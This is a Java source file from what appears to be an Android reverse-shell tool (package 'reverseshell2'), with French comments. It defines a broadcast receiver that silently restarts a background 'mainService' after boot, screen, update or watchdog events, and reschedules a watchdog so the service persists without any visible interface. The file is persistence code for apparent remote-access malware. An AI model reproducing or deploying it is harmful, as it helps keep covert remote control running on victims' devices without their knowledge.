package com.example.reverseshell2;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.util.Log;

import androidx.core.content.ContextCompat;

/**
 * Redemarre mainService apres un evenement systeme (boot, ecran, watchdog,
 * mise a jour) sans afficher d'interface.
 */
public class broadcastReciever extends BroadcastReceiver {

    static String TAG = "broadcastRecieverClass";
    public static final String ACTION_WATCHDOG = "com.example.reverseshell2.WATCHDOG";

    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent == null ? ACTION_WATCHDOG : String.valueOf(intent.getAction());
        Log.i(TAG, "Received " + action);

        // [FIX] evite d'interrompre le traitement du broadcast : on lance le
        // service directement, mainService.ensureClient() s'occupe du reste.
        try {
            Intent svc = new Intent(context, mainService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                ContextCompat.startForegroundService(context, svc);
            } else {
                context.startService(svc);
            }
            mainService.scheduleWatchdog(context);
        } catch (Throwable t) {
            Log.e(TAG, "Redemarrage mainService impossible", t);
        }
    }
}
